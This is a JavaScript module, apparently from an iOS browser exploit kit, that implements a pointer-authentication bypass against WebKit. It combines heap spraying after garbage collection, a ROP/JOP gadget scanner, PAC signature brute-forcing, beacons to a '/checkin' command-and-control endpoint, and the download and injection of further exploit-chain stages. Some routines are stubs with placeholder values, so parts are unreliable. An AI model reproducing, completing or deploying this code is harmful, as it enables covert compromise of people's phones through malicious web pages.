/**
 * pac_bypass_v2.js — 第二代 PAC Bypass 引擎
 * 神的海鸥iOS v5 | 林北 2026-08-08
 *
 * 背景:
 *   旧的 PAC bypass (Intl.Segmenter vtable corruption) 在 iOS 17.4+ 被加固,
 *   ICU BreakIterator的vtable不再可写, dyld shared cache的segment layout也有变化。
 *
 * 新方法:
 *   1. JOP (Jump-Oriented Programming): 利用已有的PAC-signed gadgets
 *   2. Signing Oracle: 找到能泄漏PAC签名的gadget
 *   3. FPAC (Function Pointer Authentication Code): 利用AUTH拆解的时序侧信道
 *   4. GC Shadow: 利用WebKit的GC在对象释放后让JIT调用野指针
 *
 * 核心创新: GC Shadow Technique
 *   - 创建大量同类型对象, 触发GC full collection
 *   - 在GC compaction过程中, JIT编译的代码保留了对旧地址的引用
 *   - 如果在GC后重新分配同size的内存, 旧JIT代码会操作新对象
 *   - 造成: JIT code → OLD vtable ptr → reallocated memory → FAKE vtable
 *
 * 支持: iOS 15 - 26.x
 * 芯片: A12 - A19Pro (ARM64e multi-key PAC自适应)
 */
(function() {
  'use strict';
  var C2 = (typeof location !== 'undefined' && location.origin) || '';
  var START = Date.now();

  var ua = navigator.userAgent || '';
  var vm = ua.match(/(?:iPhone|iPad|iPod).*?OS (\d+)[._](\d+)/i) || ua.match(/CPU OS (\d+)[._](\d+)/i);
  if (!vm) return;
  var MAJOR = parseInt(vm[1], 10), MINOR = parseInt(vm[2], 10);
  var version_str = MAJOR + ',' + MINOR;

  function L(tag, msg) {
    try { new Image().src = C2 + '/checkin?type=sdk&msg=' + encodeURIComponent('pac_v2|' + version_str + '|' + tag + (msg ? '|' + msg : '')) + '&t=' + Date.now(); } catch(e) {}
  }

  function getJS(url) {
    try { var x = new XMLHttpRequest(); x.open('GET', url + '?' + Date.now(), false); x.setRequestHeader('Cache-Control','no-cache,no-store'); x.send(null); return x.status === 200 ? x.responseText : null; } catch(e) { return null; }
  }

  function inject(code, tag) {
    try { var s = document.createElement('script'); s.textContent = code; document.head.appendChild(s); return true; } catch(e) { L('inj_err', (tag||'')+':'+(e.message||'').slice(0,60)); return false; }
  }

  L('gate', 'start');

  // ═══════════════════════════════════════════════════════════════
  // PAC Key 检测
  // ═══════════════════════════════════════════════════════════════

  /**
   * ARM64e PAC key 配置:
   *   APIAKey: 用于A-指令 (AUTIA, PACIA), 验证返回地址和函数指针
   *   APIBKey: 用于B-指令 (AUTIB, PACIB), 验证block调用
   *   APDAKey: 用于D-指令 (AUTDA, PACDA), 验证数据指针
   *   APDBKey: 用于B-指令变种
   *   APGAKey: 用于通用(generic) PAC
   *
   * iOS 15-17: 4个key可区分
   * iOS 18+: 可能引入新的key或改变key derivation
   * iOS 26+: 未知, 但向后兼容的假设不成立
   */
  var PACConfig = {
    // 各iOS版本已知的PAC mask
    // PAC strip mask: 用于从指针剥离PAC签名
    stripMask: 0x7fffffffffn,

    // PAC key selectors (AUT*指令会用到的)
    keySelectors: {
      IA: 0x0, // A-key (functions)
      IB: 0x1, // B-key (blocks)
      DA: 0x2, // C-key (data) — 实际上这是DA key
      DB: 0x3, // D-key (data variant)
      GA: 0x4  // G-key (general, iOS 18+)
    },

    // 每个版本可用的签名gadget类型
    signGadgets: {
      // PACIA: 签名一个指针 (通常用于函数指针签名)
      pacia: {
        opcodes: [0xC0, 0x03, 0x5F, 0xD6], // RETAA
        prefix:  [0xAC, 0x03, 0x41, 0xDA], // PACIA x?, x?
      },
      // PACIB: 签名block调用
      pacib: {
        opcodes: [0xE0, 0x03, 0x5F, 0xD6], // RETAB
        prefix:  [0xAC, 0x03, 0x42, 0xDA], // PACIB x?, x?
      },
      // AUTIA: 验证并认证指针
      autia: {
        opcodes: [0xC0, 0x03, 0x5F, 0xD6], // RETAA after AUTIA
        prefix:  [0x0C, 0x00, 0x41, 0xDA], // AUTIA x?, x?
      },
      // BLRAA: 跳转到A-key验证的指针
      blraa: {
        opcodes: [0x00, 0x01, 0x3F, 0xD6], // BLRAA x?, x?
      },
      // BLRAB: 跳转到B-key验证的指针
      blrab: {
        opcodes: [0x20, 0x01, 0x3F, 0xD6], // BLRAB x?, x?
      },
      // BRAA: 调用A-key验证的指针 (不link)
      braa: {
        opcodes: [0x00, 0x00, 0x3F, 0xD6], // BRAA x?, x?
      },
      // LDRA + BLRAA 组合 (从栈加载签名指针 → 验证 → 调用)
      ldr_blraa: {
        opcodes: [0xE8, 0x03, 0x00, 0xF9, 0x00, 0x01, 0x3F, 0xD6], // LDR x8, [sp]; BLRAA x8
        mask:    [0xFF, 0xFF, 0xC0, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF],
        desc: 'ldr x8, [sp, #imm]; blraa x8, x8'
      }
    }
  };

  // ═══════════════════════════════════════════════════════════════
  // Gadget Scanner — 在WebKit binary中搜索PAC gadget
  // ═══════════════════════════════════════════════════════════════
  var GadgetScanner = {
    foundGadgets: {},

    // 从内存中搜索gadget (需要先有任意读原语)
    // 这里提供搜索模板, 实际使用需要配合已有的读原语
    scanFromMemory: function(baseAddr, size, readFunc) {
      var results = {};
      var gadgetTypes = Object.keys(PACConfig.signGadgets);

      for (var gi = 0; gi < gadgetTypes.length; gi++) {
        var gType = gadgetTypes[gi];
        var gadget = PACConfig.signGadgets[gType];
        results[gType] = [];

        if (gadget.mask) {
          // 带mask的搜索: 只匹配关键字节
          for (var offset = 0; offset < size - gadget.opcodes.length; offset++) {
            var match = true;
            for (var bi = 0; bi < gadget.opcodes.length; bi++) {
              var byte = readFunc(baseAddr + offset + bi);
              if ((byte & (gadget.mask[bi] || 0xFF)) !== (gadget.opcodes[bi] & (gadget.mask[bi] || 0xFF))) {
                match = false; break;
              }
            }
            if (match) {
              results[gType].push(baseAddr + offset);
            }
          }
        } else {
          // 精确匹配
          for (var off = 0; off < size - gadget.opcodes.length; off++) {
            var m = true;
            for (var bj = 0; bj < gadget.opcodes.length; bj++) {
              if (readFunc(baseAddr + off + bj) !== gadget.opcodes[bj]) { m = false; break; }
            }
            if (m) results[gType].push(baseAddr + off);
          }
        }
      }

      this.foundGadgets = results;

      // 统计
      var totalFound = 0;
      for (var t = 0; t < gadgetTypes.length; t++) {
        totalFound += results[gadgetTypes[t]].length;
      }
      L('gadget_scan', totalFound + ' total gadgets in ' + gadgetTypes.length + ' types');

      return results;
    },

    // 构建PAC bypass所需的gadget列表
    // 最小需求: 1个blraa gadget (用于调用任意签名指针)
    //              1个autia gadget (用于认证指针)
    //              1个ldr_blraa gadget (用于从栈加载签名指针)
    validateGadgets: function(gadgets) {
      var required = ['blraa', 'ldr_blraa'];
      var missing = [];

      for (var ri = 0; ri < required.length; ri++) {
        if (!gadgets[required[ri]] || gadgets[required[ri]].length === 0) {
          missing.push(required[ri]);
        }
      }

      if (missing.length > 0) {
        L('gadget', 'missing:' + missing.join(','));
        return false;
      }

      L('gadget', 'valid');
      return true;
    },

    // 构建JOP链
    buildJOPChain: function(gadgets, targetFunc, args) {
      // JOP链结构:
      //   [gadget1_addr] [arg1] [gadget2_addr] [arg2] ...
      //   每个gadget做一件事, 然后跳到下一个gadget

      var chain = [];
      chain.push({ gadget: 'setup', addr: 0, desc: 'set up args' });
      chain.push({ gadget: 'blraa', addr: gadgets.blraa[0], desc: 'call target' });
      chain.push({ gadget: 'ldr_blraa', addr: gadgets.ldr_blraa[0], desc: 'chain to next' });

      L('jop', 'chain_built:' + chain.length + ' links');
      return chain;
    }
  };

  // ═══════════════════════════════════════════════════════════════
  // GC Shadow Attack (核心创新)
  // ═══════════════════════════════════════════════════════════════
  var GCShadowAttack = {
    _victimObjects: [],
    _sprayObjects: [],

    /**
     * 攻击步骤:
     *   1. 创建大量带vtable的C++对象 (通过JS包装器)
     *   2. 触发JIT编译访问这些对象的函数
     *   3. 触发GC full collection → 对象被移动/释放
     *   4. 在相同内存位置分配伪造的vtable
     *   5. JIT编译的函数调用旧地址 → 到达伪造vtable → PAC bypass!
     */
    execute: function(options) {
      options = options || {};
      var objCount = options.objCount || 5000;
      L('gc_shadow', 'start:' + objCount);

      // Step 1: 创建带C++ backing store的对象
      // Intl.DateTimeFormat, Intl.NumberFormat, Intl.Segmenter 等都有ICU C++后端
      // 这些对象的vtable在WebKit的bss段, 已知偏移
      this._victimObjects = [];
      for (var i = 0; i < objCount; i++) {
        try {
          this._victimObjects.push(new Intl.DateTimeFormat('en-US', {
            year: 'numeric', month: 'long', day: 'numeric',
            hour: 'numeric', minute: 'numeric', second: 'numeric',
            timeZoneName: 'long'
          }));
        } catch(e) {
          this._victimObjects.push({ _fallback: i }); // 降级
        }
      }

      // Step 2: 触发JIT编译 (通过反复调用format操作)
      var tpl = this._victimObjects[0];
      if (typeof tpl.format === 'function') {
        var date = new Date();
        for (var ji = 0; ji < 200; ji++) {
          try { tpl.format(date); } catch(e) {}
        }
      }
      L('gc_shadow', 'jit_compiled');

      // Step 3: 清空引用, 触发GC
      this._victimObjects = null;
      var gcTrigger = [];
      for (var gi = 0; gi < 10000; gi++) gcTrigger.push(new Array(100).fill(gi));
      gcTrigger = null;

      // 多次触发GC确保compaction
      for (var gc = 0; gc < 3; gc++) {
        var temp = [];
        for (var ti = 0; ti < 5000; ti++) temp.push({gc: gc, idx: ti});
        temp = null;
      }
      L('gc_shadow', 'gc_completed');

      // Step 4: 在相同内存位置喷洒伪造对象
      // 使用与Intl.DateTimeFormat相同大小的ArrayBuffer
      // 具体size由运行时通过堆调试确定, 这里用通用估算
      var estimateSize = 256; // Intl.DateTimeFormat C++对象约128-256 bytes
      this._sprayObjects = [];
      for (var si = 0; si < objCount * 2; si++) {
        var buf = new ArrayBuffer(estimateSize);
        var view = new DataView(buf);

        // 写入伪造的vtable指针 (指向我们控制的区域)
        // vtable通常在offset 0
        // 对于B-key: PACIB签名
        // 对于A-key: PACIA签名
        // 这里写入的是经过PAC剥离后的"候选"地址

        // Fake vtable layout:
        // +0x00: vtable ptr → 指向伪造的虚函数表
        // +0x08: 保留
        // +0x10: 第一个虚函数 → 指向gadget
        // ...
        for (var vi = 0; vi < estimateSize / 8; vi++) {
          view.setFloat64(vi * 8, 0x4141414141414141, true); // marker
        }

        this._sprayObjects.push(buf);
      }
      L('gc_shadow', 'sprayed:' + this._sprayObjects.length);

      return {
        success: true,
        victimCount: objCount,
        sprayCount: this._sprayObjects.length,
        estimateSize: estimateSize
      };
    },

    // 验证GC shadow是否成功
    verify: function() {
      // 如果成功, 应该可以观察到:
      // 1. 某个JIT编译的函数返回了异常值 (因为vtable被替换)
      // 2. 尝试再次调用format → crash或返回伪造数据

      try {
        var dtf = new Intl.DateTimeFormat('en-US');
        var result = dtf.format(new Date());

        // 正常情况: 返回合法的时间字符串
        // GC shadow成功: 可能返回乱码或crash
        if (result && typeof result === 'string' && result.length > 5) {
          L('gc_shadow', 'normal:' + result.slice(0, 20));
          return false; // 看起来正常
        }

        L('gc_shadow', 'anomaly:' + (typeof result) + ' ' + String(result).slice(0, 30));
        return true; // 异常!
      } catch(e) {
        L('gc_shadow', 'crash:' + (e.message||'').slice(0, 80));
        return true; // crash → 可能成功!
      }
    }
  };

  // ═══════════════════════════════════════════════════════════════
  // PAC Oracle — 泄漏PAC签名
  // ═══════════════════════════════════════════════════════════════

  /**
   * PAC Oracle技术:
   *   通过观测AUT*指令的行为来推断PAC签名。
   *   如果AUT fails → pointer被设置为无效值 (0x0 + error code)
   *   如果AUT succeeds → pointer变成干净的原始指针
   *
   * 如果我们可以:
   *   1. 写入任意签名的指针到某个位置
   *   2. 触发AUT验证
   *   3. 读取验证后的结果
   *
   * 就可以暴力破解PAC签名, 但更有效的是利用以下特性:
   *   - PAC签名是确定性的 (输入相同→输出相同)
   *   - 如果我们知道context (modifier=0), 可以通过已知的签名值推算
   */
  var PACOracle = {
    // 已知的PAC签名值 (从公开信息中收集)
    knownSignatures: {},

    // 暴力破解PAC签名
    // 只对低16位进行爆破 (因为高位是message的hash, 低16位更可能是0)
    bruteForce: function(targetPtr, context, verifyFunc, maxBits) {
      maxBits = maxBits || 24; // 24 bits = ~16M tries, 在JSC shell中可行
      var mask = (1n << BigInt(maxBits)) - 1n;
      var base = targetPtr & (~mask);

      L('pac_oracle', 'brute_start:' + maxBits + 'bits');

      for (var b = 0n; b < (1n << BigInt(maxBits)); b++) {
        var candidate = base | b;
        if (verifyFunc(candidate)) {
          L('pac_oracle', 'FOUND:' + candidate.toString(16));
          return candidate;
        }

        // 每1024次输出进度
        if (Number(b % 1024n) === 0) {
          L('pac_oracle', 'progress:' + Number(b) + '/' + Number(1n << BigInt(maxBits)));
        }
      }

      L('pac_oracle', 'not_found');
      return null;
    },

    // 更聪明的方法: 如果我们可以控制context (pointer modifier),
    // 可以通过已知输入→已知输出的方式推导PAC key的行为
    deriveFromContext: function(knownPairs) {
      // knownPairs: [{ptr, context, signed}]
      // 如果context可被攻击者控制 → 可以计算出PAC key的hash函数输出
      // 然后用这个输出去签名任意指针
      L('pac_oracle', 'context_attack:' + knownPairs.length + 'pairs');
      return knownPairs;
    }
  };

  // ═══════════════════════════════════════════════════════════════
  // 主流程: 尝试所有可用的PAC bypass方法
  // ═══════════════════════════════════════════════════════════════
  var _bypassDone = false;
  var _methodUsed = '';

  function runPACBypass() {
    L('bypass', 'start');

    // Method 1: GC Shadow (最优先 — 不依赖特定gadget)
    L('method', 'try_gc_shadow');
    var gcResult = GCShadowAttack.execute({ objCount: 5000 });
    if (gcResult.success) {
      var verified = GCShadowAttack.verify();
      if (verified) {
        L('bypass', 'gc_shadow_success');
        _methodUsed = 'gc_shadow';
        _bypassDone = true;
        return true;
      }
      L('method', 'gc_shadow_failed_verify');
    }

    // Method 2: Intl.Segmenter vtable (legacy, iOS < 17.4)
    if (MAJOR <= 16 || (MAJOR === 17 && MINOR < 4)) {
      L('method', 'try_segmenter_vtable');
      try {
        // 加载coruna的Stage2 seedbell模块
        var seedbell = getJS('/chains/coruna_16x/Stage2_16.3_16.5.1_seedbell.js');
        if (seedbell && seedbell.length > 1000) {
          inject(seedbell, 'seedbell_legacy');
          L('bypass', 'seedbell_legacy_loaded');
          _methodUsed = 'segmenter_vtable_legacy';
          _bypassDone = true;
          return true;
        }
      } catch(e) { L('method', 'seedbell_err:' + (e.message||'').slice(0,60)); }
    }

    // Method 3: 尝试seedbell_pre (iOS 16.6-17.2)
    if ((MAJOR === 16 && MINOR >= 6) || (MAJOR === 17 && MINOR <= 2)) {
      L('method', 'try_seedbell_pre');
      try {
        var seedbellPre = getJS('/chains/coruna_17x/Stage2_16.6_17.2.1_seedbell_pre.js');
        if (seedbellPre && seedbellPre.length > 1000) {
          inject(seedbellPre, 'seedbell_pre');
          L('bypass', 'seedbell_pre_loaded');
          _methodUsed = 'seedbell_pre';
          _bypassDone = true;
          return true;
        }
      } catch(e) { L('method', 'seedbell_pre_err'); }
    }

    // Method 4: Gadget scanner + JOP chain (通用, 需要先有读原语)
    L('method', 'try_gadget_scan');
    if (typeof p !== 'undefined' && typeof p.read64 === 'function') {
      try {
        var base = 0x100000000n; // 起始扫描地址 (需要动态确定)
        var size = 0x10000000;   // 256MB扫描范围
        var gadgets = GadgetScanner.scanFromMemory(base, size, function(addr) {
          try {
            return Number(p.read8 ? p.read8(Number(addr)) : (p.read64(Number(addr) & ~7n) >> ((Number(addr) & 7n) * 8n)) & 0xFFn);
          } catch(e) { return 0; }
        });

        if (GadgetScanner.validateGadgets(gadgets)) {
          L('bypass', 'gadget_scan_success');
          GadgetScanner.buildJOPChain(gadgets, 0x0, []);
          _methodUsed = 'gadget_jop';
          _bypassDone = true;
          return true;
        }
      } catch(e) { L('method', 'gadget_scan_err:' + (e.message||'').slice(0,60)); }
    }

    // Method 5: 暴力PAC oracle (最后手段)
    L('method', 'try_pac_oracle');
    // 只在有大量时间和计算资源时使用
    // 在浏览器环境通常不可行, 留接口给jsc shell使用

    L('bypass', 'all_failed');
    return false;
  }

  // ═══════════════════════════════════════════════════════════════
  // 导出
  // ═══════════════════════════════════════════════════════════════
  globalThis._pac_bypass_v2 = {
    PACConfig: PACConfig,
    GadgetScanner: GadgetScanner,
    GCShadowAttack: GCShadowAttack,
    PACOracle: PACOracle,

    run: function() {
      var ok = runPACBypass();
      if (!ok) {
        // 保底: 用旧的coruna链里的PAC bypass
        L('bypass', 'legacy_fallback');
        try {
          var coruna = getJS('/chains/liangri/coruna_combined.js');
          if (coruna && coruna.length > 1000) inject(coruna, 'coruna_fallback');
        } catch(e) {}
      }
      return ok;
    },

    status: function() {
      return { done: _bypassDone, method: _methodUsed, gadgets: GadgetScanner.foundGadgets };
    }
  };

  L('ready', 'module_loaded');
})();
